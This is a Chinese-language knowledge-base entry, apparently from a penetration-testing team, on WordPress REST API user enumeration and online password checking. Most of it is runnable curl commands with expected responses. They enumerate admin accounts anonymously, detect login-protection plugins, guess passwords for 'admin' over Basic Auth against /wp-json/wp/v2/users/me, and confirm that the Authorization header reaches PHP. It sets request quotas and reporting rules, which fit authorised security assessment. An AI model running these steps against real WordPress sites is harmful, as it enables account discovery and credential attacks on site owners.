# WordPress REST 用户枚举 + 端点级鉴权四态判据 + Basic Auth 在线口令验证面

## 一句话结论
`GET /wp-json/wp/v2/users?per_page=100` 匿名返回后台账号（id / slug / name / 作者归档 / Gravatar 哈希）；同一命名空间的 `/users/me` 却要鉴权。真正可用的判据是**三态 + 一个头穿透实验**：
- `200`（枚举成功） / `401 rest_not_logged_in`（真实路由 + 需鉴权） / `404 rest_no_route`（路径写错）；
- 再验证 `Authorization` 头**确实到达 PHP**（`vary` 变化），否则后面的"口令全错"可能只是头被网关吃掉。

## 去重提示（同族既有条目，复用前先看）
- **kb#178**：通用收割脚本（用户 + 页面 + 媒体 + 版本一起抓），重"拿数据"。
- **kb#399**：WP/WooCommerce 匿名攻击面清单（含 Store API 写、XML-RPC）。
- **kb#900**：Cloudflare + Turnstile 场景下 `/?rest_route=/wp/v2/users/me` 的 98/143/121 字节三态枚举。
- **本条**：只提供**判据**（端点级鉴权差异四态 + vary 头穿透实验 + 弱口令阴性的诚实口径）。不要重复抓数据，也不要和上面三条重建成"用户枚举"同义条目。

## 前置条件
- WordPress 站点开启 REST API（默认开启；部分安全插件整体禁用会返回 `rest_disabled`/401 HTML）。
- 零账号、零 Cookie、零 Authorization。
- `curl --noproxy '*'` 直连源站；若 `/wp-json/` 被 CDN 拦（CF 520/403/Challenge），改用 `/?rest_route=` 形态。
- 口令类验证受配额约束：**≤50 发/入口、≤5 分钟、串行**，禁止字典级强度验证。

## 步骤

### S0 正控与指纹（先证明 REST 应用层可达）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
T='https://<TARGET>'
curl -sS -k --noproxy '*' -A "$UA" -o /dev/null -w 'root=%{http_code}/%{size_download}\n' "$T/wp-json/"
curl -sS -k --noproxy '*' -A "$UA" -D - -o /dev/null "$T/wp-json/wp/v2/posts?per_page=1" | grep -i 'x-wp-total'
```
期望：`/wp-json/` 200 + 路由表（258KB 量级），`x-wp-total` 存在（真实内容数）。
路由表里重点看三处：`/wp/v2/users`、`/wp/v2/users/(?P<user_id>[\d]+|me)/application-passwords`、`/wp/v2/settings`。

### S1 主判据：匿名枚举用户
```bash
curl -sS -k --noproxy '*' -A "$UA" "$T/wp-json/wp/v2/users?per_page=100"
```
期望 200 + 数组：
```json
[{"id":2,"name":"admin","url":"","description":"","link":"https://<TARGET>/author/admin/","slug":"admin",
  "avatar_urls":{"24":"https://secure.gravatar.com/avatar/<hash>?s=24&d=mm&r=g"}}]
```
泄露字段：账号数字 ID、登录名 `slug`、显示名、作者归档 URL、Gravatar 邮箱哈希（可离线比对邮箱）。

### S2 鉴权边界三形态（同一个逻辑端点，三种写法）
```bash
for u in "/wp-json/wp/v2/users/me" "/?rest_route=/wp/v2/users/me" "/wp-json/wp/v2/users/me?_method=GET"; do
  curl -sS -k --noproxy '*' -A "$UA" -o /dev/null -w "$u -> %{http_code}/%{size_download}\n" "$T$u"
done
```
期望三形态逐字节同形：`401 / 112B`
```json
{"code":"rest_not_logged_in","message":"您目前没有登录。","data":{"status":401}}
```
含义：`/users` 匿名可读、`/users/me` 需鉴权 ⇒ **端点级权限配置差异**，不是整体开放，也不是被墙。

### S3 负控（必须做）
```bash
curl -sS -k --noproxy '*' -A "$UA" "$T/?rest_route=/wp-json/wp/v2/users/me"
```
期望 `404` + `{"code":"rest_no_route","message":"未找到匹配 URL 和请求方式的路由。","data":{"status":404}}`。
若这条也 401，说明 `rest_route` 前缀处理与你以为的不同，S2 的 401 不可采信。

### S4 登录入口组合面
```bash
curl -sS -k --noproxy '*' -A "$UA" "$T/wp-login.php" -o login.html
grep -ciE 'wordfence|limit-login|loginizer|ithemes|solid|aios|sucuri|recaptcha|turnstile|hcaptcha' login.html
```
期望 `200` 标准表单（`user_login` / `user_pass` / `redirect_to` / `testcookie`），插件关键词计数 `0` ⇒ 无验证码、无可见登录限速插件。若计数 >0，口令验证预算应下调或放弃（见 kb#105 的验证码打法）。

### S5 REST Basic Auth 口令验证（小配额）
```bash
curl -sS -k --noproxy '*' -A "$UA" -u "admin:<PASS>" \
  -o /tmp/r.txt -w 'auth=%{http_code}/%{size_download}\n' "$T/wp-json/wp/v2/users/me"
```
三态判读：
| 响应 | 含义 |
|---|---|
| `401 / 112B` `rest_not_logged_in` | 凭据错误（与匿名基线同形） |
| `200` + 用户对象 | **口令正确**（立即停手并固化证据） |
| `403 / rest_forbidden` | 多半被安全插件/权限墙拦，不能当"口令错误" |

**应用密码分支**：`-u "admin:abcd efgh ijkl mnop qrst uvwx"`（24 位空格分隔）若返回的形态与普通口令**完全同形**，说明应用密码分支未启用或与普通口令共用同一判定；若出现 `200` 说明站点用应用密码会话。

### S6 Authorization 头穿透判据（决定 S5 是真是假）
```bash
curl -sS -k --noproxy '*' -A "$UA" -D - -o /dev/null "$T/wp-json/wp-site-health/v1/tests/authorization-header" | grep -i '^vary:'
curl -sS -k --noproxy '*' -A "$UA" -u 'admin:AAAAAAAAAAAAAAAAAAAAAA==' -D - -o /dev/null \
  "$T/wp-json/wp-site-health/v1/tests/authorization-header" | grep -i '^vary:'
```
期望：不带 Basic 时 `vary: Accept-Encoding,Cookie,Origin`；带 Basic 后变成 `... ,Authorization`。
⇒ 证明 `Authorization` **真实穿透 Apache/网关到达 PHP**，前面所有 401 都是真实凭据校验失败，而不是头被 `mod_rewrite`/边缘剥离。

### S7（可选）用户名第二路交叉确认
```bash
for i in 1 2 3; do curl -sS -k --noproxy '*' -A "$UA" -o /dev/null -w "author=$i %{http_code} %{redirect_url}\n" "$T/?author=$i"; done
```
`301 → /author/<slug>/` 与 S1 的 slug 互证；顺带可发现 S1 未列出的账号（`per_page` 被截断时）。

## 判据汇总
| 观测 | 结论 |
|---|---|
| `/wp/v2/users` 200 + 用户数组 | 匿名用户枚举成立 |
| `/wp/v2/users/me` 401 `rest_not_logged_in`（三形态同形） | 真实路由存在且需鉴权（端点级差异） |
| `/?rest_route=/wp-json/...` 404 `rest_no_route` | 负控正常，S2 的 401 可信 |
| `/wp-login.php` 200 且安全插件关键词 0 命中 | 组合成"账号已知 + 可在线试口令"面 |
| vary 增加 `Authorization` | 头未被剥离，口令验证结果可信 |
| 20 发全部 401/112B 同形 | 本批候选非有效口令（**不等于**站点无弱口令） |

## 定级与边界
- **low**：单独看只是用户枚举 + 登录入口暴露，未取得任何凭据。
- 真实价值：把"未知用户名"变成"已知 `admin` + 已知登录名/ID/邮箱哈希"，并由 `application-passwords` 路由证明**应用密码通道存在**——这是后续任何口令/应用密码验证的精确寻址键。
- 报告里必须把三件事分开写：① 枚举成立；② 口令验证面存在；③ 是否命中口令（本次 **20/20 阴性**，不得写成"存在弱口令"）。
- 弱口令阴性 ≠ 面关闭；若该站有已知自动化脚本（如 GitHub 仓库里 `WP_USER=admin` + `HTTPBasicAuth` 打 `/users/me`），说明这条路在运维层面是"设计用法"，值得继续。

## 常见失败原因
| 现象 | 原因 / 处置 |
|---|---|
| `/wp-json/` 返回 CF 520/403/Challenge | 改用 `/?rest_route=/wp/v2/...` 形态（kb#900） |
| `/wp/v2/users` 返回 401 `rest_cannot_access` | 安全插件禁用了匿名用户列表；本条不成立，改走 `?author=N` 与 sitemap |
| 所有路径都 401 同形 | 可能被统一鉴权中间件包裹；先看 `/wp-json/` 根是否 200，再判断 |
| `/users/me` 200 但无用户对象 | 软 200/缓存；对同 URL 加 `-H 'Cache-Control: no-cache'` 重取 |
| 502/000/响应被改写 | 走代理了；`--noproxy '*'` 直连源站（该站代理 CONNECT 常 502） |
| 口令验证 429/403 | 有登录限速/安全插件；立即停手，不得绕过（红线：≤50 发/入口、≤5 分钟） |
| 主机突然 connection refused | 源站 web server 停监听（常见于被前序任务打停）；换时间窗或换同源资产，别把网络故障记成阴性 |